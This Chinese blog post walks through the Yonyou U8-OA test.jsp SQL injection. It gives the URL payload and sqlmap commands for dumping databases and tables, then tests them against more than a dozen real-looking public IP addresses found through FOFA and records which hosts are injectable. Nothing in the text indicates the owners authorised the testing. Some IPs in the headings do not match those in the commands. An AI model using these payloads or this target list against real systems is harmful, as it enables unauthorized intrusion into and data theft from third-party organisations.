---
title: "用友 OA 漏洞复现"
date: 2023-08-22
category: "SQL注入"
tags: ["漏洞"]
description: "原理：该漏洞是由于test.jsp页面未对用户的输入做严格的过滤，攻击者可利用该漏洞在未授权的情况下，构造恶意数据执行SQL注入攻击，最终造成信息泄露或恶意文件上传。"
---
> 注：本文原配的截图在站点迁移中丢失，现仅保留文字操作过程。

**原理：该漏洞是由于test.jsp页面未对用户的输入做严格的过滤，攻击者可利用该漏洞在未授权的情况下，构造恶意数据执行SQL注入攻击，最终造成信息泄露或恶意文件上传。**

sqlmap 语句参数含义：

- `--batch`：自动选是
- `--dbs`：查询所有数据库
- `--schema`：查询源数据库（包含定义数据的数据）
- `-D`：指定数据库
- `-p`：指定要扫描的参数
- `--tables`：查看所有的表

## 第一个样例

### 一、使用FOFA搜索引擎查询使用用友U8-OA的IP地址与端口

用友OA办公界面如下：

本例使用IP:端口为：218.202.98.188:9000

### 二、漏洞复现

#### 1、对漏洞进行初步检测与查询

使用如下payload：

```php
ip:port/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT%20MD5(1))
```

在url地址后加入payload进行测试，发现回显成功，表明网站确实存在漏洞

#### 2、使用sqlmap对漏洞进行进一步验证

使用语句：

```text
c:\sqlmap>python sqlmap.py -u "http://ip:port/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT%20md5(1))" -p "S1" --batch --dbs 
```

对数据库进行探测

之后再探测数据表：

```text
c:\sqlmap>python sqlmap.py -u "http://ip:port/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT%20md5(1))" -p "S1" --batch --D information_schema --tables
```

## 其他例子

### 一、218.21.32.202:8060

使用payload对漏洞进行初步检测和查询：

```text
http://218.21.32.202:8060/yyoa//common/js/menu/test.jsp?doType=101&S1=(SELECT%20MD5(1))
```

使用语句：

```text
c:\sqlmap>sqlmap.py -u "[http://ip](https://link.zhihu.com/?target=http%3A//ip):port/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT%20md5(1))" -p "S1" --batch --dbs 
```

对数据库进行探测，探测结果如下图所示：

结果中显示all tested parameters do not appear to be injectable，意味着无法进行SQL注入利用漏洞。

### 二、116.113.99.158:8085

使用payload对漏洞进行初步检测和查询：

之后使用sqlmap对数据库进行探测：

```text
python sqlmap.py -u "http://116.113.99.158:8085/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT%20md5(1))" -p "S1" --batch --dbs
```

探测结果如下所示：

探测出数据库，因此存在漏洞。

此外可以对数据表进行探测：

```text
python sqlmap.py -u "http://116.113.99.158:8085/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT%20md5(1))" -p "S1" --batch -D information_schema --tables
```

成功探测。

### 三、222.133.58.26:8888

可以显示页面

在地址后添加payload进行初步测试，测试结果如下：

猜测该地址下无法进行SQL注入。使用sqlmap进行验证

与预测结果相同，由于界面为404所以无法进行SQL注入，应该有对用友U8-OA的漏洞进行修复。

### 四、59.50.11.61:9090

使用payload进行初步测试，页面为404

### 五、115.236.80.21:9000

使用payload进行页面初步测试，页面为404

### 六、61.138.14.58:8100

使用payload对页面进行初步测试：

```text
61.138.104.58:8100/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT+MD5(1))
```

注：在URL语句中，%20与+的作用相同，都用来表示空格

使用sqlmap对数据库进行探测，实现SQL注入：检测结果注入成功

```text
python sqlmap.py -u "61.138.104.58:8100/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT+MD5(1))" -p "S1" --batch --dbs
```

查看数据表情况：

```text
python sqlmap.py -u "61.138.104.58:8100/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT+MD5(1))" -p "S1" --batch -D information_schema --tables
```

SQL注入成功，存在漏洞

### 七、119.187.117.22:9090

使用payload对网站进行初步检查，并未泄露md5值：

使用sqlmap尝试进行SQL注入，注入失败：

### 八、58.247.11.78:9090

使用payload添加在url语句后进行初步测试，测试结果为页面出现404

### 九、113.200.244.42:8888

使用payload对页面进行初步测试：MD5值泄露，存在漏洞

```text
113.200.244.42:8888/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT+MD5(1))
```

使用sqlmap进行进一步检查：

```text
python sqlmap.py -u "113.200.244.42:8888/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT+MD5(1))" -p "S1" --batch --dbs
```

SQL注入成功，接下来可以查看数据库information\_schema中的数据表

```text
python sqlmap.py -u "113.200.244.42:8888/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT+MD5(1))" -p "S1" --batch -D information_schema --tables
```

成功查看数据表！

### 十、110.0.67.157:38080

使用payload进行初步测试，成功返回MD5值：

使用sqlmap进行测试，返回数据库如下：

查看information\_schema数据库中表的内容，如下：

### 十一、122.228.136.174:8071

使用payload进行初步检测，检测结果如下图：返回MD5值，证明存在漏洞

之后使用sqlmap进行测试：

```text
python sqlmap.py -u "122.228.136.174:8071/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT%20MD5(1))" -p "S1" --batch --dbs
```

返回数据库。再查看information\_schema数据表：

查看成功 存在漏洞

### 十二、113.240.25.188:8088

使用payload进行初步检测，检测结果如下：返回MD5值，认为存在漏洞可进行SQL注入

利用sqlmap进行sql注入：

```text
python sqlmap.py -u "http://113.240.255.188:8088/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT+MD5(1))" -p "S1" --batch --dbs
```

可以查看数据库表项：以information\_schema为例：

存在漏洞！

### 十三、218.76.139.134:8085

使用payload进行初步检测，结果如下：

使用sqlmap进行进一步测试：

```text
python sqlmap.py -u "http://218.76.139.134:8085/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT+MD5(1))" -p "S1" --batch --dbs
```

unable to connect to the target URL，无法成功泄露数据库
